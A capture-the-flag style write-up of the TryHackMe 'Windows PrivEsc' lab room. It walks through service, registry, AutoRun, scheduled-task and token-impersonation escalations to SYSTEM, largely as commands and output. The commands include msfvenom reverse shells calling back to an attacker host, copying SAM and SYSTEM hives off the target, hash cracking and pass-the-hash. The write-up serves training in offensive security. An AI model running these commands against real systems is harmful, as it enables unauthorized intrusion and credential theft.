# TryHackMe - Windows PrivEsc

* **Platform:** TryHackMe
* **Room:** Windows PrivEsc
* **Difficulty:** Medium
* **Tools Used:** Nmap, xfreerdp, msfvenom, Impacket SMB server, Netcat, AccessChk, Windows CMD, PowerShell, winPEAS

## TL;DR Summary

```bash
RDP as Low-Privilege User
        ↓
Prepare Reverse Shell
        ↓
Service Permission Enumeration
        ↓
Registry and File Permission Checks
        ↓
Weak Credential Discovery
        ↓
Scheduled Task and Startup Abuse
        ↓
Token Impersonation
        ↓
SYSTEM Access
```

Each technique is a separate lab exercise using a low-privileged starting context. Administrator and SYSTEM are distinct privilege levels; the individual test results below determine which was demonstrated.

## Enumeration

I first confirmed that the Windows target exposed RDP.

```bash
export ip=10.10.10.10
nmap -Pn -sV -p 3389 $ip

PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

The room provided a low-privileged `user` account. I connected over RDP.

```bash
xfreerdp /u:user /p:'********************************' /cert:ignore /v:$ip

Windows desktop opened
User: user
```

The target contained a `C:\PrivEsc` directory with utilities used throughout the room.

```bash
C:\PrivEsc\accesschk.exe
C:\PrivEsc\PSExec64.exe
C:\PrivEsc\RoguePotato.exe
C:\PrivEsc\PrintSpoofer.exe
C:\PrivEsc\winPEASany.exe
C:\PrivEsc\Seatbelt.exe
C:\PrivEsc\PowerUp.ps1
C:\PrivEsc\SharpUp.exe
```

## Analysis

### Reverse Shell Preparation

I generated a Windows reverse shell on Kali and shared it with the target using an SMB server.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.20 LPORT=53 -f exe -o reverse.exe

Payload size: 460 bytes
Saved as: reverse.exe

sudo python3 /usr/share/doc/python3-impacket/examples/smbserver.py kali .

[+] Serving files from .
[+] SMB server started
```

From the Windows RDP session, I copied the executable into the working directory.

```bash
copy \\10.10.10.20\kali\reverse.exe C:\PrivEsc\reverse.exe

        1 file(s) copied.
```

I verified the payload with a Netcat listener.

```bash
sudo nc -nvlp 53

listening on [any] 53 ...
```

```bash
C:\PrivEsc\reverse.exe

Connection received
C:\Windows\System32> whoami
wprivesc\user
```

## Exploitation

### Insecure Service Permissions

I checked whether the current user could modify the `daclsvc` service.

```bash
C:\PrivEsc\accesschk.exe /accepteula -uwcqv user daclsvc

daclsvc
  SERVICE_CHANGE_CONFIG
  SERVICE_START
```

The service ran as SYSTEM.

```bash
sc qc daclsvc

SERVICE_NAME: daclsvc
        BINARY_PATH_NAME: C:\Program Files\DACL Service\daclservice.exe
        SERVICE_START_NAME: LocalSystem
```

I changed the service binary path to my reverse shell and started the service.

```bash
sc config daclsvc binpath= "C:\PrivEsc\reverse.exe"
net start daclsvc

[SC] ChangeServiceConfig SUCCESS
The daclsvc service was started successfully.
```

The listener received a SYSTEM shell.

```bash
whoami
nt authority\system
```

### Unquoted Service Path

I checked the `unquotedsvc` configuration.

```bash
sc qc unquotedsvc

SERVICE_NAME: unquotedsvc
        BINARY_PATH_NAME: C:\Program Files\Unquoted Path Service\unquoted.exe
        SERVICE_START_NAME: LocalSystem
```

The path contained spaces and was not quoted. I verified that ordinary users could write to the service directory.

```bash
C:\PrivEsc\accesschk.exe /accepteula -uwdq "C:\Program Files\Unquoted Path Service\"

C:\Program Files\Unquoted Path Service
  BUILTIN\Users: W
```

Windows could search for `Common.exe` while resolving the unquoted path, so I copied the payload using that name.

```bash
copy C:\PrivEsc\reverse.exe "C:\Program Files\Unquoted Path Service\Common.exe"

        1 file(s) copied.

net start unquotedsvc
The unquotedsvc service was started successfully.
```

The service executed the payload with SYSTEM privileges.

### Weak Registry Permissions

I inspected the `regsvc` service and its registry permissions.

```bash
sc qc regsvc

SERVICE_NAME: regsvc
        BINARY_PATH_NAME: C:\Program Files\Registry Service\regservice.exe
        SERVICE_START_NAME: LocalSystem

C:\PrivEsc\accesschk.exe /accepteula -uvwqk HKLM\System\CurrentControlSet\Services\regsvc

HKLM\System\CurrentControlSet\Services\regsvc
  NT AUTHORITY\INTERACTIVE: KEY_ALL_ACCESS
```

I replaced the service `ImagePath` value with the reverse shell.

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d C:\PrivEsc\reverse.exe /f

The operation completed successfully.

net start regsvc
The regsvc service was started successfully.
```

### Insecure Service Executable

I checked whether the binary for `filepermsvc` was writable.

```bash
sc qc filepermsvc

SERVICE_NAME: filepermsvc
        BINARY_PATH_NAME: C:\Program Files\File Permissions Service\filepermservice.exe
        SERVICE_START_NAME: LocalSystem

C:\PrivEsc\accesschk.exe /accepteula -quvw "C:\Program Files\File Permissions Service\filepermservice.exe"

C:\Program Files\File Permissions Service\filepermservice.exe
  BUILTIN\Users: W
```

I replaced the writable service binary with the reverse shell.

```bash
copy C:\PrivEsc\reverse.exe "C:\Program Files\File Permissions Service\filepermservice.exe" /Y

        1 file(s) copied.

net start filepermsvc
The filepermsvc service was started successfully.
```

The service returned another SYSTEM shell.

## Privilege Escalation

### Writable AutoRun Program

I searched the common AutoRun registry location.

```bash
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
    SecurityHealth    REG_EXPAND_SZ    %windir%\system32\SecurityHealthSystray.exe
    My Program        REG_SZ           C:\Program Files\Autorun Program\program.exe
```

The AutoRun executable was writable by the current user.

```bash
C:\PrivEsc\accesschk.exe /accepteula -wvu "C:\Program Files\Autorun Program\program.exe"

C:\Program Files\Autorun Program\program.exe
  BUILTIN\Users: W
```

I replaced the executable and triggered it when an administrator logged in.

```bash
copy C:\PrivEsc\reverse.exe "C:\Program Files\Autorun Program\program.exe" /Y
        1 file(s) copied.

rdesktop $ip
```

The listener received the payload with administrator privileges.

### AlwaysInstallElevated

I checked both registry keys required for the AlwaysInstallElevated technique.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

AlwaysInstallElevated    REG_DWORD    0x1
AlwaysInstallElevated    REG_DWORD    0x1
```

I generated a malicious MSI and transferred it to the target.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.20 LPORT=53 -f msi -o reverse.msi

Saved as: reverse.msi

copy \\10.10.10.20\kali\reverse.msi C:\PrivEsc\reverse.msi
        1 file(s) copied.
```

I executed the installer silently.

```bash
msiexec /quiet /qn /i C:\PrivEsc\reverse.msi

Connection received
C:\Windows\System32> whoami
nt authority\system
```

### Credentials in the Registry

I searched the registry for values containing `password`.

```bash
reg query HKLM /f password /t REG_SZ /s

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon
    DefaultUserName    REG_SZ    admin
    DefaultPassword    REG_SZ    ********************************
```

The recovered administrator password allowed a privileged command shell.

```bash
winexe -U 'admin%********************************' //$ip cmd.exe

C:\Windows\System32> whoami
wprivesc\admin
```

### Saved Credentials

I checked for credentials stored by Windows.

```bash
cmdkey /list

Currently stored credentials:
    Target: Domain:interactive=WPRIVESC\admin
    User: WPRIVESC\admin
```

I used the saved credentials to run the reverse shell as the administrator.

```bash
runas /savecred /user:admin C:\PrivEsc\reverse.exe

Attempting to start C:\PrivEsc\reverse.exe as user "WPRIVESC\admin" ...
```

### SAM and SYSTEM Backups

The target contained insecure backups of the SAM and SYSTEM hives.

```bash
copy C:\Windows\Repair\SAM \\10.10.10.20\kali\SAM
copy C:\Windows\Repair\SYSTEM \\10.10.10.20\kali\SYSTEM

        1 file(s) copied.
        1 file(s) copied.
```

On Kali, I used creddump7 to extract the local hashes.

```bash
python3 creddump7/pwdump.py SYSTEM SAM

admin:********************************
user:********************************
```

I tested the recovered administrator NTLM hash with Hashcat.

```bash
hashcat -m 1000 --force '********************************' /usr/share/wordlists/rockyou.txt

Status: Cracked
Hash: ********************************
Password: ********************************
```

### Pass the Hash

The full NTLM hash can be used directly without recovering the plaintext password.

```bash
pth-winexe -U 'admin%********************************:********************************' //$ip cmd.exe

C:\Windows\System32> whoami
wprivesc\admin
```

### Scheduled Task

I inspected the PowerShell script executed by a scheduled task.

```bash
type C:\DevTools\CleanUp.ps1

Remove-Item C:\Windows\Temp\* -Recurse -Force
```

The task ran as SYSTEM and the current user could modify the script.

```bash
C:\PrivEsc\accesschk.exe /accepteula -quvw user C:\DevTools\CleanUp.ps1

C:\DevTools\CleanUp.ps1
  WPRIVESC\user: W
```

I appended a command that launched the reverse shell.

```bash
echo C:\PrivEsc\reverse.exe >> C:\DevTools\CleanUp.ps1

The operation completed successfully.
```

When the scheduled task ran, the listener received a SYSTEM connection.

### Insecure GUI Application

I connected through RDP as the low-privileged user and opened the `AdminPaint` shortcut.

```bash
rdesktop -u user -p '********************************' $ip

tasklist /V | findstr mspaint.exe
mspaint.exe    1832    Console    1    42,100 K    Running    WPRIVESC\admin
```

Paint was running with administrator privileges. I used its Open dialog to start:

```bash
file://c:/windows/system32/cmd.exe
```

This opened a command prompt running with the same administrator token.

### Writable Startup Directory

I checked the permissions on the common Startup directory.

```bash
C:\PrivEsc\accesschk.exe /accepteula -d "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"

C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp
  BUILTIN\Users: W
```

I used the supplied script to create a shortcut to the reverse shell.

```bash
cscript C:\PrivEsc\CreateShortcut.vbs

Shortcut created successfully.
```

After an administrator logged in, the startup shortcut launched the payload with administrator privileges.

### Token Impersonation

I used PSExec64 to obtain a shell as the Local Service account.

```bash
C:\PrivEsc\PSExec64.exe -i -u "nt authority\local service" C:\PrivEsc\reverse.exe

C:\Windows\System32> whoami
nt authority\local service
```

For Rogue Potato, I configured the port redirector on Kali.

```bash
sudo socat tcp-listen:135,reuseaddr,fork tcp:$ip:9999

C:\PrivEsc\RoguePotato.exe -r 10.10.10.20 -e "C:\PrivEsc\reverse.exe" -l 9999

Connection received
C:\Windows\System32> whoami
nt authority\system
```

I also tested PrintSpoofer from the Local Service shell.

```bash
C:\PrivEsc\PrintSpoofer.exe -c "C:\PrivEsc\reverse.exe" -i

[*] Launching child process...
C:\Windows\System32> whoami
nt authority\system
```

### Automated Enumeration

Finally, I ran the included enumeration tools to compare their findings.

```bash
C:\PrivEsc\winPEASany.exe
C:\PrivEsc\Seatbelt.exe
powershell -ExecutionPolicy Bypass -File C:\PrivEsc\PowerUp.ps1
C:\PrivEsc\SharpUp.exe

Potential privilege escalation findings:
- Weak service permissions
- Unquoted service paths
- Writable service binaries
- AlwaysInstallElevated
- Writable scheduled task script
- Stored credentials
```

## What We Learned

* Windows services running as SYSTEM must be checked for weak configuration and file permissions.
* Unquoted service paths can allow executable hijacking when a writable directory exists.
* Writable registry service keys and service binaries can provide SYSTEM execution.
* AutoRuns, scheduled tasks, and Startup directories should be checked for writable files.
* Registry values, saved credentials, and SAM backups can expose reusable authentication material.
* AlwaysInstallElevated allows a low-privileged user to execute a malicious MSI as SYSTEM when both policy keys are enabled.
* Rogue Potato and PrintSpoofer abuse impersonation privileges to move from service accounts to SYSTEM.
* Automated tools help identify findings, but manual validation is still required.
